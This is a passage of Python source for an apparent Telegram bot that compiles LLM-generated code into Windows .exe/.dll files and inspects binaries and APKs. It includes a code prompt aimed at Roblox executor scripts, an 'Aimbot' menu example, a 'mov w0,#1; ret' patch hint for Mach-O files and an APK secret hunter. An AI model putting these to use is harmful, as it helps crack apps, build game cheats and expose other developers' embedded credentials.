    async def _run(cmd: Sequence[str]) -> Tuple[int, str]:
        if card:
            card.check_cancel()
        return await run_cmd(list(cmd), cwd=root, timeout=CFG.build_timeout, card=card)

    logs: List[str] = []

    if lang in ("cpp", "c++", "c"):
        ext = ".c" if lang == "c" else ".cpp"
        if entry_path is None or not entry_path.exists():
            candidates = sorted(root.glob(f"*{ext}")) or sorted(root.glob("**/main.*"))
            if not candidates:
                return BuildResult(False, None, f"Không tìm thấy file nguồn {ext}.")
            entry_path = candidates[0]
        if tgt == "exe":
            cc = _which("x86_64-w64-mingw32-g++", "x86_64-w64-mingw32-gcc")
            if not cc:
                return BuildResult(
                    False, None,
                    "Thiếu mingw-w64 → không build được .exe tại đây.\n"
                    "Cài: apt install -y mingw-w64 (hoặc đổi target sang .so).",
                )
            out = outdir / "app.exe"
            cmd = [cc, "-std=c++17" if ext == ".cpp" else "-std=c11", "-O2",
                   "-static", "-static-libgcc", "-static-libstdc++", "-o", str(out),
                   str(entry_path), *libs, "-lws2_32", "-luser32", "-lgdi32"]
        elif tgt == "dll":
            cc = _which("x86_64-w64-mingw32-g++", "x86_64-w64-mingw32-gcc")
            if not cc:
                return BuildResult(False, None, "Thiếu mingw-w64 → không build được .dll tại đây.")
            out = outdir / "app.dll"
            cmd = [cc, "-std=c++17", "-O2", "-shared", "-o", str(out),
                   str(entry_path), *libs, "-static-libgcc", "-static-libstdc++",
                   "-Wl,--kill-at", "-lws2_32", "-luser32", "-lgdi32"]
        else:
            cc = _which("g++", "gcc", "clang++")
            if not cc:
                return BuildResult(False, None, "Thiếu g++/gcc trên máy này.")
            out = outdir / "libapp.so"
            cmd = [cc, "-std=c++17" if ext == ".cpp" else "-std=c11", "-O2",
                   "-shared", "-fPIC", "-o", str(out), str(entry_path), *libs]
        rc, log_text = await _run(cmd)
        logs.append(f"$ {' '.join(cmd)}\n{log_text}")
        if (rc != 0 or not out.exists()) and "WinMain" in log_text:
            # wWinMain cần -municode (hoặc ngược lại) → thử lại 1 lần
            alt = list(cmd)
            if "-municode" in alt:
                alt.remove("-municode")
            else:
                alt.insert(1, "-municode")
            rc, log_text = await _run(alt)
            logs.append(f"$ {' '.join(alt)} (retry)\n{log_text}")
        if rc != 0 or not out.exists():
            return BuildResult(False, None, "\n".join(logs))
        return BuildResult(True, out, "\n".join(logs))

    if lang in ("cs", "csharp", "c#"):
        exe_files = sorted(root.glob("*.cs"))
        if not exe_files:
            return BuildResult(False, None, "Không có file .cs nào.")
        mcs = _which("mcs", "csc")
        if mcs:
            out = outdir / ("app.dll" if tgt == "dll" else "app.exe")
            cmd = [mcs, "-optimize+", f"-target:{'library' if tgt == 'dll' else 'exe'}",
                   f"-out:{out}", *[str(f) for f in exe_files]]
            rc, log_text = await _run(cmd)
            logs.append(f"$ {' '.join(cmd)}\n{log_text}")
            if rc == 0 and out.exists():
                return BuildResult(True, out, "\n".join(logs))
            return BuildResult(False, None, "\n".join(logs))
        dotnet = _which("dotnet")
        if not dotnet:
            return BuildResult(False, None, "Thiếu mono-mcs hoặc dotnet-sdk → không build được C#.")
        csproj = root / "App.csproj"
        csproj.write_text(
            "<Project Sdk=\"Microsoft.NET.Sdk\">\n  <PropertyGroup>\n"
            f"    <OutputType>{'Library' if tgt == 'dll' else 'Exe'}</OutputType>\n"
            "    <TargetFramework>net8.0</TargetFramework>\n"
            "    <Nullable>disable</Nullable>\n    <ImplicitUsings>disable</ImplicitUsings>\n"
            "    <AssemblyName>app</AssemblyName>\n    <EnableDefaultCompileItems>true</EnableDefaultCompileItems>\n"
            "  </PropertyGroup>\n</Project>\n",
            encoding="utf-8",
        )
        rc, log_text = await _run([dotnet, "publish", "-c", "Release", "-o", str(outdir)])
        logs.append(f"$ dotnet publish\n{log_text}")
        if rc != 0:
            return BuildResult(False, None, "\n".join(logs))
        found = list(outdir.glob("app.exe")) + list(outdir.glob("app.dll"))
        if found:
            return BuildResult(True, found[0], "\n".join(logs))
        return BuildResult(False, None, "\n".join(logs) + "\nKhông thấy app.exe/app.dll.")

    if lang == "go":
        gob = _which("go")
        if not gob:
            return BuildResult(False, None, "Thiếu Go toolchain.")
        out = outdir / ("app.exe" if tgt == "exe" else "app")
        env = {"GOOS": "windows" if tgt == "exe" else "linux", "GOARCH": "amd64", "CGO_ENABLED": "0"}
        if not (root / "go.mod").exists():
            await _run([gob, "mod", "init", "v89app"])
        rc, log_text = await _run([gob, "build", "-o", str(out), "."])
        logs.append(f"$ go build\n{log_text}")
        if rc == 0 and out.exists():
            return BuildResult(True, out, "\n".join(logs))
        # fallback: set env properly
        rc2, log2 = await run_cmd([gob, "build", "-o", str(out), "."], cwd=root,
                                  timeout=CFG.build_timeout, card=card, env_extra=env)
        logs.append(f"$ go build (env)\n{log2}")
        if rc2 == 0 and out.exists():
            return BuildResult(True, out, "\n".join(logs))
        return BuildResult(False, None, "\n".join(logs))

    if lang == "rust":
        rtc = _which("rustc")
        if not rtc:
            return BuildResult(False, None, "Thiếu rustc.")
        src = entry_path or next(iter(sorted(root.glob("*.rs"))), None)
        if not src:
            return BuildResult(False, None, "Không có file .rs nào.")
        out = outdir / "app"
        rc, log_text = await _run([rtc, "-O", "-o", str(out), str(src)])
        logs.append(f"$ rustc\n{log_text}")
        return BuildResult(rc == 0 and out.exists(), out if out.exists() else None, "\n".join(logs))

    if lang == "lua":
        luac = _which("luac", "luac5.4")
        src = entry_path or next(iter(sorted(root.glob("*.lua"))), None)
        if not luac or not src:
            return BuildResult(False, None, "Không có luac → chỉ gửi source .lua.")
        rc, log_text = await _run([luac, "-p", str(src)])
        logs.append(f"$ luac -p\n{log_text or 'cú pháp OK'}")
        return BuildResult(rc == 0, src, "\n".join(logs))

    if lang == "python":
        src = entry_path or next(iter(sorted(root.glob("*.py"))), None)
        if not src:
            return BuildResult(False, None, "Không có file .py nào.")
        rc, log_text = await run_cmd([sys.executable, "-m", "py_compile", str(src)],
                                     cwd=root, timeout=60, card=card)
        logs.append(f"$ py_compile\n{log_text or 'cú pháp OK'}")
        return BuildResult(rc == 0, src, "\n".join(logs))

    # ngôn ngữ không biên dịch được ở server → trả source
    src = entry_path or next(iter(sorted(root.glob("*"))), None)
    return BuildResult(bool(src), src, f"Ngôn ngữ '{language}' không có compiler trên server — gửi source.")


# ═══════════════════════════════════════════════════════════════════════════════
# 7. CODE GENERATOR (LLM) + AUTO-FIX
# ═══════════════════════════════════════════════════════════════════════════════
CODE_SYSTEM = """Bạn là V89 Code Factory — kỹ sư phần mềm cấp cao, chuyên viết code chạy được ngay.

QUY TẮC BẮT BUỘC:
1. Chỉ trả về ĐÚNG MỘT OBJECT JSON, không markdown, không giải thích ngoài JSON.
2. Schema:
{
  "name": "tên_project_ngan",
  "language": "cpp|cs|python|lua|go|rust|swift|js|java",
  "target": "exe|dll|so|py|none",
  "entry": "main.cpp",
  "libraries": ["-lws2_32"],
  "files": [{"path": "main.cpp", "content": "toàn bộ code"}],
  "notes": "hướng dẫn dùng ngắn gọn bằng tiếng Việt"
}
3. Code phải TỰ CHỨA (self-contained), không phụ thuộc thư viện ngoài trừ lib chuẩn + win32.
4. Với C++ Windows (.exe/.dll): dùng API Win32 thuần, biên dịch bằng x86_64-w64-mingw32-g++ -std=c++17,
   KHÔNG dùng MSVC header, KHÔNG dùng #pragma comment, KHÔNG cần .rc/.def.
   Hàm export của DLL phải có: extern "C" __declspec(dllexport)
5. Với C#: dùng .NET Framework API cơ bản, biên dịch bằng mcs hoặc dotnet publish.
6. Với Lua (Roblox): dùng API executor chuẩn (game:GetService, task.wait), không dùng require.
7. Code phải có xử lý lỗi, không bịa API không tồn tại. Nếu không chắc API, dùng cách đơn giản nhất chắc chắn chạy.
8. Tuyệt đối không trả code giả lập kiểu "// TODO: implement" cho phần cốt lõi.
"""


async def generate_code(
    request: str,
    language: str = "auto",
    target: str = "auto",
    extra_context: str = "",
) -> Dict[str, Any]:
    prompt = f"""YÊU CẦU: {request}

Ngôn ngữ mong muốn: {language}
Đầu ra mong muốn: {target}
{extra_context}

Hãy trả JSON theo schema. Nếu ngôn ngữ = auto, tự chọn ngôn ngữ phù hợp nhất với yêu cầu.
Nếu người dùng muốn .exe/.dll → language phải là cpp hoặc cs.
Nếu muốn .so → cpp.
Nếu là script game (Roblox) → lua, target none.
"""
    data = await llm_json(prompt, system=CODE_SYSTEM, max_tokens=6000)
    if not isinstance(data, dict):
        raise V89Error("LLM trả về không phải object JSON.")
    data.setdefault("files", [])
    data.setdefault("language", language if language != "auto" else "python")
    data.setdefault("target", target if target != "auto" else "none")
    if not data["files"]:
        raise V89Error("LLM không sinh file nào (files rỗng).")
    return data


async def fix_code(
    data: Dict[str, Any],
    build_log: str,
    request: str,
) -> Dict[str, Any]:
    files_dump = "\n\n".join(
        f"### {f.get('path')}\n{f.get('content')}" for f in data.get("files", [])
    )[:24000]
    prompt = f"""Code dưới đây BIÊN DỊCH LỖI. Hãy sửa cho biên dịch được.

YÊU CẦU GỐC: {request}

LOG LỖI:
{truncate(build_log, 4000)}

CODE HIỆN TẠI:
{files_dump}

Trả lại ĐÚNG schema JSON như cũ với toàn bộ file đã sửa (không trả diff, trả full file).
"""
    fixed = await llm_json(prompt, system=CODE_SYSTEM, max_tokens=6000)
    if not isinstance(fixed, dict) or not fixed.get("files"):
        raise V89Error("Auto-fix không trả file.")
    for key in ("language", "target", "entry", "libraries"):
        fixed.setdefault(key, data.get(key))
    return fixed


# ═══════════════════════════════════════════════════════════════════════════════
# 8. MENU BUILDER — AI sinh InlineKeyboard từ ngôn ngữ tự nhiên
# ═══════════════════════════════════════════════════════════════════════════════
MENU_SYSTEM = """Bạn là V89 Menu Builder. Biến câu nói tự nhiên thành menu Telegram.

Chỉ trả ĐÚNG một JSON:
{
  "title": "tiêu đề menu (ngắn, có emoji)",
  "body": "một dòng mô tả",
  "rows": [
    [{"text": "🎯 Aimbot", "action": "text", "value": "Mở Aimbot: ..."}],
    [{"text": "🌐 Web", "action": "url", "value": "https://example.com"}]
  ]
}
action chỉ được là: "text" (bot trả lời value), "url" (mở link), "command" (gửi lệnh value).
Tối đa 3 nút mỗi hàng, tối đa 12 nút, text mỗi nút ≤ 30 ký tự.
"""


def build_keyboard(menu_id: str, rows: List[List[Dict[str, Any]]]) -> InlineKeyboardMarkup:
    kb_rows: List[List[InlineKeyboardButton]] = []
    for r_idx, row in enumerate(rows[:8]):
        if not isinstance(row, list):
            continue
        kb_row: List[InlineKeyboardButton] = []
        for c_idx, btn in enumerate(row[:3]):
            if not isinstance(btn, dict):
                continue
            label = str(btn.get("text") or "…")[:60]
            action = str(btn.get("action") or "text").lower()
            value = str(btn.get("value") or "")
            if action == "url" and value.startswith("http"):
                kb_row.append(InlineKeyboardButton(text=label, url=value))
            else:
                kb_row.append(
                    InlineKeyboardButton(
                        text=label, callback_data=f"m:{menu_id}:{r_idx}:{c_idx}"
                    )
                )
        if kb_row:
            kb_rows.append(kb_row)
    kb_rows.append([InlineKeyboardButton(text="🗑 Đóng menu", callback_data=f"m:close:{menu_id}")])
    return InlineKeyboardMarkup(inline_keyboard=kb_rows)


async def create_menu(user_id: int, request: str) -> Tuple[str, str, InlineKeyboardMarkup]:
    data = await llm_json(f"Tạo menu cho yêu cầu: {request}", system=MENU_SYSTEM, max_tokens=1500)
    if not isinstance(data, dict):
        raise V89Error("Menu JSON không hợp lệ.")
    rows = data.get("rows") or []
    if not rows:
        raise V89Error("AI không tạo được nút nào.")
    menu_id = uuid.uuid4().hex[:8]
    save_menu(menu_id, user_id, str(data.get("title") or "Menu"), data)
    title = str(data.get("title") or "🎛 Menu")
    body = str(data.get("body") or "Bấm nút bên dưới:")
    return title, body, build_keyboard(menu_id, rows)


# ═══════════════════════════════════════════════════════════════════════════════
# 9. DOC GENERATOR
# ═══════════════════════════════════════════════════════════════════════════════
DOC_SYSTEM = """Bạn là V89 Doc Factory. Viết tài liệu kỹ thuật rõ ràng, có cấu trúc,
dùng markdown, tiếng Việt (trừ khi yêu cầu khác). Không lan man, không disclaimer."""


async def generate_doc(request: str) -> str:
    return await llm_text(request, system=DOC_SYSTEM, max_tokens=4500)


# ═══════════════════════════════════════════════════════════════════════════════
# 10. BINARY INSPECTION (Mach-O / ELF / PE / IPA / APK)
# ═══════════════════════════════════════════════════════════════════════════════
MH_MAGIC = 0xFEEDFACE
MH_MAGIC_64 = 0xFEEDFACF
FAT_MAGIC = 0xCAFEBABE


def detect_format(data: bytes) -> str:
    if len(data) < 8:
        return "unknown"
    if data[:4] in (b"\xcf\xfa\xed\xfe", b"\xce\xfa\xed\xfe"):
        return "Mach-O 64" if data[:4] == b"\xcf\xfa\xed\xfe" else "Mach-O 32"
    if data[:4] in (b"\xfe\xed\xfa\xcf", b"\xfe\xed\xfa\xce"):
        return "Mach-O (BE)"
    if data[:4] == b"\xca\xfe\xba\xbe":
        return "Mach-O Fat"
    if data[:4] == b"\x7fELF":
        return "ELF"
    if data[:2] == b"MZ":
        return "PE/Windows"
    if data[:4] == b"dex\n":
        return "DEX"
    if data[:4] == b"\x00asm":
        return "WASM"
    if data[:4] == b"PK\x03\x04":
        return "ZIP (IPA/APK/JAR)"
    return "unknown"


def macho_header_info(data: bytes) -> Dict[str, Any]:
    info: Dict[str, Any] = {}
    with contextlib.suppress(Exception):
        if data[:4] == b"\xca\xfe\xba\xbe":
            nfat = struct.unpack(">I", data[4:8])[0]
            info["fat_slices"] = nfat
            info["format"] = "Mach-O Fat"
            return info
        magic = struct.unpack("<I", data[:4])[0]
        is64 = magic == MH_MAGIC_64
        if is64:
            _, cputype, cpusub, ftype, ncmds, sizeofcmds, flags, _res = struct.unpack(
                "<IIIIIIII", data[:32]
            )
        else:
            _, cputype, cpusub, ftype, ncmds, sizeofcmds, flags = struct.unpack(
                "<IIIIIII", data[:28]
            )
        arch = {0x0100000C: "arm64", 0x01000007: "x86_64", 12: "arm", 7: "x86"}.get(
            cputype, hex(cputype)
        )
        info.update(
            {
                "format": "Mach-O 64" if is64 else "Mach-O 32",
                "arch": arch,
                "filetype": ftype,
                "ncmds": ncmds,
                "sizeofcmds": sizeofcmds,
                "flags": hex(flags),
            }
        )
    return info


def elf_info(data: bytes, name: str = "") -> List[str]:
    """Header ELF 32/64 (LE/BE): arch, type, entry, section, libs, stripped."""
    lines: List[str] = []
    if len(data) < 64 or data[:4] != b"\x7fELF":
        return lines
    ei_class, ei_data = data[4], data[5]
    bits = 64 if ei_class == 2 else 32
    endian = "<" if ei_data == 1 else ">"
    try:
        if bits == 64:
            (e_type, e_machine) = struct.unpack(endian + "HH", data[16:20])
            e_entry, e_phoff, e_shoff = struct.unpack(endian + "QQQ", data[24:48])
            e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx = struct.unpack(
                endian + "HHHHH", data[54:64]
            )
        else:
            (e_type, e_machine) = struct.unpack(endian + "HH", data[16:20])
            e_entry, e_phoff, e_shoff = struct.unpack(endian + "III", data[24:36])
            e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx = struct.unpack(
                endian + "HHHHH", data[42:52]
            )
    except struct.error:
        return lines

    machines = {3: "x86", 8: "MIPS", 20: "PowerPC", 40: "ARM", 62: "x86-64",
                183: "AArch64 (arm64)", 243: "RISC-V", 22: "S390"}
    types = {1: "REL (object)", 2: "EXEC (static/non-PIE)", 3: "DYN (PIE/shared lib)", 4: "CORE"}
    lines.append(f"  · ELF{bits} {'LE' if endian == '<' else 'BE'} · "
                 f"{machines.get(e_machine, hex(e_machine))} · {types.get(e_type, hex(e_type))}")
    lines.append(f"  · entry: {e_entry:#x} · segments: {e_phnum} · sections: {e_shnum}")

    # đọc tên section để biết stripped / static / android / interpreter
    names: List[str] = []
    if e_shoff and e_shnum and e_shentsize and len(data) > e_shoff:
        with contextlib.suppress(Exception):
            str_off = str_size = 0
            base = e_shoff + e_shstrndx * e_shentsize
            if bits == 64:
                _, _, _, _, str_off, str_size = struct.unpack(endian + "IIQQQQ", data[base:base + 40])
            else:
                _, _, _, _, str_off, str_size = struct.unpack(endian + "IIIIII", data[base:base + 24])
            strtab = data[str_off:str_off + str_size]
            for i in range(min(e_shnum, 96)):
                off = e_shoff + i * e_shentsize
                name_off = struct.unpack(endian + "I", data[off:off + 4])[0]
                end = strtab.find(b"\x00", name_off)
                if name_off < len(strtab) and end > name_off:
                    names.append(strtab[name_off:end].decode("ascii", "replace"))
    if names:
        lines.append("  · section: " + ", ".join(n for n in names[:14] if n))
        if ".symtab" not in names:
            lines.append("  · 🔒 stripped (không có .symtab) — dùng search_symbol kiểu strings")
        if ".interp" in names:
            lines.append("  · dynamic (có .interp) — nhớ check NEEDED libs")
        else:
            lines.append("  · static (không có .interp)")
        if ".note.android.ident" in names or "libc.so" in " ".join(names):
            lines.append("  · 🤖 ELF Android (build cho NDK)")
    return lines


def pe_info(data: bytes) -> List[str]:
    """Header PE: arch, subsystem, entry RVA, sections, .NET, DLL flag."""
    lines: List[str] = []
    if len(data) < 0x40 or data[:2] != b"MZ":
        return lines
    try:
        e_lfanew = struct.unpack("<I", data[0x3C:0x40])[0]
        if data[e_lfanew:e_lfanew + 4] != b"PE\x00\x00":
            return lines
        coff = e_lfanew + 4
        machine, nsec, _ts, _psym, _nsym, opt_size, chars = struct.unpack(
            "<HHIIIHH", data[coff:coff + 20]
        )
        opt = coff + 20
        magic = struct.unpack("<H", data[opt:opt + 2])[0]
        is64 = magic == 0x20B
        entry = struct.unpack("<I", data[opt + 16:opt + 20])[0]
        image_base = struct.unpack("<Q" if is64 else "<I", data[opt + 24:opt + (32 if is64 else 28)])[0]
        subsystem = struct.unpack("<H", data[opt + 68:opt + 70])[0]
    except struct.error:
        return lines

    machines = {0x14C: "x86 (32-bit)", 0x8664: "x86-64", 0xAA64: "ARM64", 0x1C0: "ARM",
                0x1C4: "ARM Thumb-2", 0x200: "IA64"}
    subs = {1: "NATIVE", 2: "GUI (Windows app)", 3: "CONSOLE", 9: "Windows CE",
            10: "EFI", 14: "XBOX"}
    lines.append(f"  · PE{'32+' if is64 else '32'} · {machines.get(machine, hex(machine))} · "
                 f"subsystem {subs.get(subsystem, subsystem)}")
    lines.append(f"  · entry RVA: {entry:#x} · image base: {image_base:#x} · sections: {nsec}")
    if chars & 0x2000:
        lines.append("  · kiểu DLL (IMAGE_FILE_DLL)")

    sec_off = opt + opt_size
    sections: List[str] = []
    for i in range(min(nsec, 32)):
        off = sec_off + i * 40
        if off + 40 > len(data):
            break
        raw_name = data[off:off + 8].rstrip(b"\x00")
        vsize, vaddr, rsize, rptr = struct.unpack("<IIII", data[off + 8:off + 24])
        sec_chars = struct.unpack("<I", data[off + 36:off + 40])[0]
        flags = []
        if sec_chars & 0x20000000:
            flags.append("X")
        if sec_chars & 0x80000000:
            flags.append("W")
        if sec_chars & 0x40000000:
            flags.append("R")
        sections.append(f"{raw_name.decode('latin-1')}({vaddr:#x}/{vsize:#x}{'/' + ''.join(flags) if flags else ''})")
    if sections:
        lines.append("  · section: " + ", ".join(sections))

    with contextlib.suppress(Exception):
        ddir = opt + (112 if is64 else 96)
        clr_rva = struct.unpack("<I", data[ddir + 14 * 8:ddir + 14 * 8 + 4])[0]
        if clr_rva:
            lines.append("  · .NET assembly (có CLR header) — dùng dnSpy/ILSpy đọc IL")
    return lines


def dex_info(data: bytes) -> List[str]:
    """Header DEX: version, số string/type/method/class + sample class."""
    lines: List[str] = []
    if len(data) < 112 or data[:4] != b"dex\n":
        return lines
    version = data[4:7].decode("ascii", "replace")
    try:
        (file_size, header_size, _endian_tag) = struct.unpack("<III", data[32:44])
        string_ids_size, string_ids_off = struct.unpack("<II", data[56:64])
        type_ids_size, type_ids_off = struct.unpack("<II", data[64:72])
        method_ids_size = struct.unpack("<I", data[88:92])[0]
        class_defs_size, class_defs_off = struct.unpack("<II", data[96:104])
    except struct.error:
        return lines
    lines.append(f"  · DEX version {version} · size {human_bytes(file_size)} · header {header_size}")
    lines.append(f"  · strings: {string_ids_size} · types: {type_ids_size} · "
                 f"methods: {method_ids_size} · classes: {class_defs_size}")

    # sample tên class: class_defs → class_idx(type_ids) → descriptor_idx(string_ids)
    sample: List[str] = []
    with contextlib.suppress(Exception):
        for i in range(min(class_defs_size, 24)):
            cdef = class_defs_off + i * 32
            class_idx = struct.unpack("<I", data[cdef:cdef + 4])[0]
            if class_idx >= type_ids_size:
                continue
            tid = type_ids_off + class_idx * 4
            desc_idx = struct.unpack("<I", data[tid:tid + 4])[0]
            if desc_idx >= string_ids_size:
                continue
            sid = string_ids_off + desc_idx * 4
            s_off = struct.unpack("<I", data[sid:sid + 4])[0]
            end = data.find(b"\x00", s_off)
            if 0 < s_off < len(data) and end > s_off:
                sample.append(data[s_off:end].decode("utf-8", "replace"))
    if sample:
        lines.append("  · class mẫu: " + ", ".join(sample[:10]))
    if class_defs_size <= 3 and string_ids_size < 5000:
        lines.append("  · ⚠️ dex rất nhỏ — nhiều khả năng app bị pack (shell giữ dex thật)")
    return lines


APK_PACKERS = {
    "libjiagu": "360 Jiagu", "libjgdtc": "360 Jiagu", "libsgmain": "Alibaba Security",
    "libmobisec": "Alibaba MobiSec", "libDexHelper": "Bangcle", "libsecexe": "Bangcle",
    "libshella": "Tencent Legu", "libshell": "Tencent Legu", "libnesec": "NetEase Yidun",
    "libbaiduprotect": "Baidu Protect", "libprotectClass": "Baidu Protect",
    "libexec.so": "Tencent (libexec)", "libtup.so": "Tencent (libtup)",
    "libapp.so": "Flutter/Unity (AOT, không phải packer)",
}


def container_kind(path: Path) -> str:
    """ZIP con là IPA / APK / JAR / ZIP thường."""
    try:
        with zipfile.ZipFile(path) as zf:
            names = zf.namelist()
    except Exception:  # noqa: BLE001
        return "ZIP"
    if any(n.startswith("Payload/") for n in names):
        return "IPA"
    if "AndroidManifest.xml" in names or any(n.startswith("classes") and n.endswith(".dex") for n in names):
        return "APK"
    if "META-INF/MANIFEST.MF" in names:
        return "JAR"
    return "ZIP"


def apk_info(path: Path) -> List[str]:
    """Thông tin APK: dex, ABI, native lib, chữ ký, packer, quyền (nếu có aapt)."""
    lines: List[str] = []
    try:
        with zipfile.ZipFile(path) as zf:
            names = zf.namelist()
            infos = {i.filename: i for i in zf.infolist()}
    except Exception as exc:  # noqa: BLE001
        return [f"  · ❌ không mở được APK: {exc}"]

    dex = sorted(n for n in names if n.startswith("classes") and n.endswith(".dex"))
    abis = sorted({n.split("/")[1] for n in names if n.startswith("lib/") and n.count("/") >= 2})
    sos = sorted(n for n in names if n.startswith("lib/") and n.endswith(".so"))
    signed = [n for n in names if n.startswith("META-INF/") and
              n.upper().endswith((".RSA", ".DSA", ".EC", ".SF"))]
    total_uncompressed = sum(i.file_size for i in infos.values())

    lines.append(f"  · APK · {len(names)} entry · giải nén {human_bytes(total_uncompressed)}")
    lines.append(f"  · classes.dex: {', '.join(dex) or '— (bị pack?)'}")
    lines.append(f"  · ABI: {', '.join(abis) or '— (không có native lib)'} · {len(sos)} .so")
    lines.append("  · chữ ký: " + ("có (" + ", ".join(signed[:3]) + ")" if signed else "❌ chưa ký (debug/zipalign thô)"))

    packed = sorted({APK_PACKERS[k] for k in APK_PACKERS
                     if any(k.lower() in n.lower() for n in names)})
    if packed:
        lines.append("  · ⚠️ dấu hiệu packer/obfuscator: " + ", ".join(packed))

    manifest = "AndroidManifest.xml" in names
    lines.append(f"  · AndroidManifest.xml: {'có' if manifest else '❌ thiếu (file lạ)'}")

    aapt = _which("aapt2") or _which("aapt") or _which("apkanalyzer")
    if aapt and manifest:
        with contextlib.suppress(Exception):
            tool = Path(aapt).name
            if tool == "apkanalyzer":
                cmd = [aapt, "manifest", "print", str(path)]
            elif tool == "aapt":
                cmd = [aapt, "dump", "badging", str(path)]
            else:
                cmd = [aapt, "dump", "badging", str(path)]
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=30).stdout
            for line in out.splitlines():
                if line.startswith("package:"):
                    lines.append("  · " + line[len("package:"):].strip()[:180])
                    break
            perms = [ln.split("'")[1] for ln in out.splitlines()
                     if ln.startswith("uses-permission:") and "'" in ln]
            if perms:
                lines.append("  · quyền: " + ", ".join(sorted(set(p.split(".")[-1] for p in perms))[:14]))
    else:
        lines.append("  · (cài aapt2 để đọc package/quyền: apt install aapt)")
    return lines


def apk_scan(path: Path, work: Optional[Path] = None) -> str:
    """Soi APK: manifest/dex/abi → ELF từng .so → strings secrets trong dex."""
    lines = [f"📦 {path.name} — {human_bytes(path.stat().st_size)}"]
    lines += apk_info(path)
    work = work or (user_dir(0) / f"apk_{int(time.time())}")
    work.mkdir(parents=True, exist_ok=True)
    try:
        with zipfile.ZipFile(path) as zf:
            names = zf.namelist()
            dex_names = [n for n in names if n.startswith("classes") and n.endswith(".dex")]
            so_names = [n for n in names if n.startswith("lib/") and n.endswith(".so")]

            lines.append("\n🧬 DEX:")
            secrets: Dict[str, List[str]] = {}
            for dn in dex_names[:4]:
                data = zf.read(dn)
                lines.append(f"  · {dn} ({human_bytes(len(data))})")
                lines += dex_info(data)
                found = hunt_secrets(data)
                for kind, vals in found.items():
                    secrets.setdefault(kind, [])
                    for v in vals:
                        if v not in secrets[kind]:
                            secrets[kind].append(v)

            lines.append("\n🧩 NATIVE LIBS (ELF):")
            for sn in so_names[:8]:
                data = zf.read(sn)
                lines.append(f"  · {sn} ({human_bytes(len(data))})")
                lines += elf_info(data, sn)
            if len(so_names) > 8:
                lines.append(f"  · … +{len(so_names) - 8} .so nữa")

            url_files = [n for n in names if n.startswith("assets/")
                         and n.lower().endswith((".json", ".txt", ".xml", ".js", ".lua"))]
            if url_files:
                lines.append("\n📂 assets đáng soi: " + ", ".join(url_files[:10])
                             + (f" (+{len(url_files) - 10})" if len(url_files) > 10 else ""))
        if secrets:
            lines.append("\n🔑 SECRET trong dex (giới hạn 6/nhóm):")
            for kind, vals in secrets.items():
                lines.append(f"  · {kind}: " + ", ".join(vals[:6]))
    except Exception as exc:  # noqa: BLE001
        lines.append(f"❌ lỗi khi soi APK: {type(exc).__name__}: {exc}")
    jadx = _which("jadx")
    if jadx and dex_names:
        lines.append(f"\n🛠 có jadx ({jadx}) — giải mã ra Java: "
                     f"<code>jadx -d out {path}</code>")
    return "\n".join(lines)


def detect_arch(path: Path, data: Optional[bytes] = None) -> Tuple[int, int]:
    """Trả (capstone_arch, capstone_mode) theo format file. Dùng cho disassemble."""
    if not HAS_CAPSTONE:
        return 0, 0
    data = data if data is not None else path.read_bytes()[:1024]
    fmt = detect_format(data)
    if fmt == "ELF" and len(data) >= 20:
        endian = "<" if data[5] == 1 else ">"
        machine = struct.unpack(endian + "H", data[18:20])[0]
        if machine == 183:
            return capstone.CS_ARCH_ARM64, capstone.CS_MODE_ARM  # type: ignore[attr-defined]
        if machine == 40:
            return capstone.CS_ARCH_ARM, capstone.CS_MODE_THUMB  # type: ignore[attr-defined]
        if machine == 62:
            return capstone.CS_ARCH_X86, capstone.CS_MODE_64  # type: ignore[attr-defined]
        if machine == 3:
            return capstone.CS_ARCH_X86, capstone.CS_MODE_32  # type: ignore[attr-defined]
    if fmt == "PE/Windows" and len(data) >= 0x40:
        with contextlib.suppress(Exception):
            e_lfanew = struct.unpack("<I", data[0x3C:0x40])[0]
            machine = struct.unpack("<H", data[e_lfanew + 4:e_lfanew + 6])[0]
            if machine == 0x8664:
                return capstone.CS_ARCH_X86, capstone.CS_MODE_64  # type: ignore[attr-defined]
            if machine == 0x14C:
                return capstone.CS_ARCH_X86, capstone.CS_MODE_32  # type: ignore[attr-defined]
            if machine == 0xAA64:
                return capstone.CS_ARCH_ARM64, capstone.CS_MODE_ARM  # type: ignore[attr-defined]
    return capstone.CS_ARCH_ARM64, capstone.CS_MODE_ARM  # type: ignore[attr-defined]


def binary_info(path: Path) -> str:
    data = path.read_bytes()[: 8 * 1024 * 1024]
    fmt = detect_format(data)
    kind = container_kind(path) if fmt.startswith("ZIP") else ""
    label = {"APK": "APK (Android)", "IPA": "IPA (iOS)", "JAR": "JAR", "ZIP": "ZIP"}.get(kind, fmt)
    lines = [
        f"📦 <b>{html_escape(path.name)}</b>",
        f"Kích thước: {human_bytes(path.stat().st_size)}",
        f"Định dạng: <b>{label}</b>",
    ]
    if fmt.startswith("Mach-O"):
        info = macho_header_info(data)
        for k, v in info.items():
            lines.append(f"  · {k}: {v}")
        encrypted = data.find(b"\x00\x00\x80\x52\xc0\x03\x5f\xd6")
        lines.append(f"  · gợi ý patch mov w0,#1; ret tại offset: {hex(encrypted) if encrypted > 0 else '—'}")
    elif fmt == "ELF":
        lines += elf_info(data, path.name)
    elif fmt == "PE/Windows":
        lines += pe_info(data)
    elif fmt == "DEX":
        lines += dex_info(data)
    if HAS_LIEF and fmt in ("Mach-O 64", "Mach-O 32", "Mach-O Fat", "ELF", "PE/Windows"):
        with contextlib.suppress(Exception):
            parsed = lief.parse(str(path))
            if parsed is not None:
                with contextlib.suppress(Exception):
                    lines.append(f"  · lief: {parsed.header().file_type}")
                with contextlib.suppress(Exception):
                    lines.append(f"  · symbols: {len(list(parsed.symbols))}")
                with contextlib.suppress(Exception):
                    libs = [l.name for l in parsed.libraries][:10]
                    if libs:
                        lines.append("  · libs: " + ", ".join(libs))
                with contextlib.suppress(Exception):
                    if hasattr(parsed, "has_encryption_info") and parsed.has_encryption_info:
                        lines.append("  · ⚠️ binary bị mã hoá FairPlay (cần dump từ thiết bị)")
    elif not HAS_LIEF and fmt != "DEX":
        lines.append("  · (cài lief để đọc sâu hơn: pip install lief)")
    if kind == "APK":
        lines += apk_info(path)
    elif fmt == "ZIP (IPA/APK/JAR)":
        with contextlib.suppress(Exception), zipfile.ZipFile(path) as zf:
            names = zf.namelist()
            lines.append(f"  · {len(names)} entry")
